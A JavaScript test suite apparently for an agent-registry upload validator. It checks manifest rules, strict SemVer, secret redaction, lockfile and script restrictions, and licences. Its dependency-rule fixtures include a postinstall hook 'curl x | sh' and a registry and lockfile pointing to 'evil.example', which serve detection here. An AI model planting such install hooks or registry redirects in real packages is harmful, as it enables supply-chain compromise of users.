import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import path from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { dependencyFindings } from "../src/deps.mjs";
import { licenceFindings } from "../src/licence.mjs";
import { registryRules, vendoredRules } from "../src/registry-rules.mjs";
import { secretFindings } from "../src/secrets.mjs";
import { unpack } from "../src/unpack.mjs";
import { fixture, upload } from "./helpers.mjs";

const here = path.dirname(fileURLToPath(import.meta.url));
const manifestOf = (files) => JSON.parse(files.get("omega.hub.json").toString("utf8"));
const rulesOf = (list) => list.map((item) => item.rule);

test("vendor/reserved.json is byte-identical to the registry's reserved.json", (t) => {
  const registryPath = path.join(here, "..", "..", "..", "futureagi", "omega_hub", "rules", "reserved.json");
  if (!existsSync(registryPath)) {
    t.skip("futureagi/omega_hub/rules/reserved.json not present in this branch");
    return;
  }
  const vendored = readFileSync(path.join(here, "..", "vendor", "reserved.json"));
  const registry = readFileSync(registryPath);
  assert.ok(vendored.equals(registry));
});

test("good passes R1-R13 and U1-U8", () => {
  const files = fixture("good");
  const unpacked = unpack(upload(files), { tier: "community" });
  const vendored = vendoredRules(unpacked, manifestOf(files));
  assert.deepEqual([...vendored.manifest, ...vendored.licence], []);
  assert.deepEqual(registryRules(manifestOf(files), { tier: "community", hints: { name: "good-agent", version: "1.0.0" } }), []);
});

test("trust-tag fails U7", () => {
  const files = fixture("trust-tag");
  assert.deepEqual(rulesOf(registryRules(manifestOf(files), { tier: "community" })), ["U7"]);
});

test("U1, U2, U3, U4, U5, U6 and U8", () => {
  const manifest = manifestOf(fixture("good"));
  const taken = registryRules(manifest, { tier: "community", context: { versionTaken: true } });
  assert.deepEqual(rulesOf(taken), ["U1"]);
  const { disclosure, version, ...bare } = manifest;
  assert.ok(disclosure && version);
  assert.deepEqual([...new Set(rulesOf(registryRules(bare, { tier: "community" })))], ["U1", "U2"]);
  assert.deepEqual(rulesOf(registryRules({ ...manifest, author: { ...manifest.author, kind: "maintainer" } }, { tier: "community" })), ["U3"]);
  assert.deepEqual(rulesOf(registryRules(manifest, { tier: "community", hints: { name: "other-name" } })), ["U4"]);
  const remix = { ...manifest, remix_of: "future-agi/first-agent@1.0.0" };
  assert.deepEqual(rulesOf(registryRules(remix, { tier: "community", context: { remixTargetOk: false } })), ["U5"]);
  assert.deepEqual(rulesOf(registryRules(remix, { tier: "community", context: { remixTargetOk: true, remixTargetBlocked: true } })), ["U6"]);
  assert.deepEqual(registryRules(remix, { tier: "community", context: { remixTargetOk: true } }), []);
  const moved = registryRules(manifest, { tier: "community", context: { movedTo: "acme/weather" } });
  assert.deepEqual(rulesOf(moved), ["U8"]);
  assert.match(moved[0].message, /This entry is now `acme\/weather`: set `id` to `weather`/);
});

test("U1 and U5 take strict SemVer only: no leading zeros, at most 6 digits a part", () => {
  const manifest = manifestOf(fixture("good"));
  for (const version of ["0.0.0", "1.0.0", "1.10.0", "999999.0.1"]) {
    assert.deepEqual(registryRules({ ...manifest, version }, { tier: "community" }), [], version);
  }
  for (const version of ["1.0.03", "01.0.9", "1.00.0", "1.0.0000001", "1000000.0.0", "1.0", "1.0.0-rc.1", "1.0.0\n", " 1.0.0"]) {
    assert.deepEqual(rulesOf(registryRules({ ...manifest, version }, { tier: "community" })), ["U1"], JSON.stringify(version));
  }
  const remix = (ref) => registryRules({ ...manifest, remix_of: ref }, { tier: "community", context: { remixTargetOk: true } });
  assert.deepEqual(remix("future-agi/first-agent@1.0.0"), []);
  assert.deepEqual(rulesOf(remix("future-agi/first-agent@1.0.03")), ["U5"]);
  assert.deepEqual(rulesOf(remix("future-agi/first-agent@01.0.0")), ["U5"]);
});

test("secret is blocked and every match is redacted", () => {
  const findings = secretFindings(fixture("secret"));
  assert.ok(findings.length >= 2 && findings.every((item) => item.severity === "block" && item.file === "config.mjs"));
  const text = JSON.stringify(findings);
  assert.ok(!text.includes("Q7Q7Q7Q7Q7"), "the key value leaked into the report");
  assert.match(text, /redacted/);
});

test("a word-like literal is not a credential, a token-like one is", () => {
  const files = new Map([["a.mjs", Buffer.from('const env = { OMEGA_MODEL_API_KEY: "local-endpoint-needs-no-key" };\n')]]);
  assert.deepEqual(secretFindings(files), []);
  const token = new Map([["b.mjs", Buffer.from('const SERVICE_TOKEN = "Zk3r9QpL2vXw8NmT4yHc6BdF";\n')]]);
  assert.deepEqual(secretFindings(token).map((item) => item.rule), ["secret"]);
});

test("dependency rules D1-D3", () => {
  const files = new Map([
    ["package.json", Buffer.from(JSON.stringify({ dependencies: { "@omega/core": "npm:@future-agi/omega-core@^1", "left-pad": "1.0.0" }, scripts: { postinstall: "curl x | sh" } }))],
    [".npmrc", Buffer.from("registry=https://evil.example/\n")],
    ["package-lock.json", Buffer.from('{"resolved": "https://evil.example/left-pad.tgz"}')],
  ]);
  assert.deepEqual(rulesOf(dependencyFindings(files)).sort(), ["D1", "D2", "D3", "D3"]);
  assert.deepEqual(dependencyFindings(fixture("good")), []);
});

test("an entry's scripts are from a short list", () => {
  const found = (scripts, rel = "package.json") => dependencyFindings(new Map([[rel, Buffer.from(JSON.stringify({ type: "module", scripts }))]]));
  assert.deepEqual(found({ build: "x", dev: "x", format: "x", lint: "x", start: "x", test: "x", typecheck: "x" }), []);
  assert.deepEqual(found({}), []);
  for (const name of ["deploy", "release", "pretest", "Test", "test:unit", ""]) {
    for (const rel of ["package.json", "Package.json", "tools/package.json"]) {
      const [item, ...rest] = found({ test: "node --test", [name]: "x" }, rel);
      assert.deepEqual([item.rule, item.severity, item.file, rest], ["D2", "block", rel, []], name);
      assert.ok(item.message.startsWith(`scripts names "${name}";`), item.message);
    }
  }
  for (const value of [["x"], "x", null, 1]) assert.deepEqual(rulesOf(found(value)), ["D2"], JSON.stringify(value));
  const many = found(Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`${"n".repeat(200)}${i}`, "x"])));
  assert.equal(many.length, 1);
  assert.match(many[0].message, / and 295 more;/);
  assert.ok(many[0].message.length < 400);
});

test("one package.json means one thing to every package manager", () => {
  const found = (text) => rulesOf(dependencyFindings(new Map([["package.json", Buffer.from(text)]])));
  for (const text of [
    '{"scripts":{"test":"a"},"scripts":{}}', '{"scripts":{"test":"a","test":"b"}}', '{"type":"module","\\u0074ype":"module"}',
    '{"keywords":[{"a":1,"a":2}]}', '{"name":"a\\"}{,b","name":"c"}', '{"__proto__":{}}',
  ]) assert.deepEqual(found(text), ["D1"], text);
  for (const text of [
    '{"a":{"name":1},"name":2,"b":[{"name":1},{"name":1}]}', '{"keywords":["name","name"],"name":"name"}', '{"note":"\\"name\\":1,","name":"x"}',
    '{"config":{"proto":1}}', "[1,1]", "null",
  ]) assert.deepEqual(found(text), [], text);
});

test("an Omega package is asked for by its published name, and an entry has no commands of its own", () => {
  const found = (pkg) => dependencyFindings(new Map([["package.json", Buffer.from(JSON.stringify(pkg))]]));
  const asks = (spec) => found({ dependencies: { "@omega/core": spec } });
  for (const spec of ["npm:@future-agi/omega-core@^1", "npm:@future-agi/omega-core@1.13.2"]) assert.deepEqual(asks(spec), [], spec);
  for (const spec of ["*", "^1", "git+https://example.com/x.git", "file:lib", "https://example.com/x.tgz", "npm:@future-agi/omega-memory@^1", "npm:other@1", 1, null]) {
    const [item, ...rest] = asks(spec);
    assert.deepEqual([item.rule, item.fix, rest], ["D1", 'write "@omega/core": "npm:@future-agi/omega-core@^1"', []], String(spec));
  }
  for (const pkg of [{ bin: "x.mjs" }, { bin: { playwright: "x.mjs" } }, { directories: { bin: "bin" } }]) assert.deepEqual(rulesOf(found(pkg)), ["D2"]);
  assert.deepEqual(found({ directories: { doc: "docs" } }), []);
});

test("what a run has left is no part of an upload", () => {
  const found = dependencyFindings(new Map([[".omega/runs/a.json", Buffer.from("{}")], [".omega/b.json", Buffer.from("{}")]]));
  assert.deepEqual(found.map((item) => [item.rule, item.file]), [["D3", ".omega/runs/a.json"]]);
  assert.deepEqual(dependencyFindings(new Map([["docs/omega.md", Buffer.from("x")]])), []);
});

test("nothing steers what npm installs beside the dependencies", () => {
  const pkg = (value) => dependencyFindings(new Map([["package.json", Buffer.from(JSON.stringify(value))]]));
  for (const field of ["overrides", "resolutions", "workspaces", "bundleDependencies", "bundledDependencies", "pnpm", "packageManager", "devEngines"]) {
    assert.deepEqual(rulesOf(pkg({ type: "module", [field]: {} })), ["D1"], field);
  }
  assert.deepEqual(pkg({ private: true, type: "module" }), []);
  for (const field of ["dependencies", "devDependencies", "optionalDependencies", "peerDependencies"]) {
    for (const value of ["1", ["x@^1"], null, 1]) assert.deepEqual(rulesOf(pkg({ [field]: value })), ["D1"], `${field} ${JSON.stringify(value)}`);
    assert.deepEqual(pkg({ [field]: {} }), [], field);
  }
  for (const lock of ["package-lock.json", "Package-Lock.json", "npm-shrinkwrap.json", "pnpm-lock.yaml", "yarn.lock", "bun.lock", ".yarnrc.yml", ".NPMRC", "pnpm-workspace.yaml", ".pnpmfile.mjs", "pnpmfile.js", "package.yaml", "Package.YAML", "package.json5"]) {
    const found = dependencyFindings(new Map([[lock, Buffer.from("https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz")]]));
    assert.deepEqual(rulesOf(found), ["D3"], lock);
  }
});

test("licence: allowlist and a LICENSE file that disagrees", () => {
  const files = fixture("curl-probe");
  assert.deepEqual(licenceFindings(manifestOf(files), files), []);
  const apache = { ...manifestOf(files), license: "Apache-2.0" };
  assert.deepEqual(rulesOf(licenceFindings(apache, files)), ["licence-mismatch"]);
  assert.deepEqual(rulesOf(licenceFindings({ ...apache, license: "GPL-3.0" }, files)), ["R13"]);
});
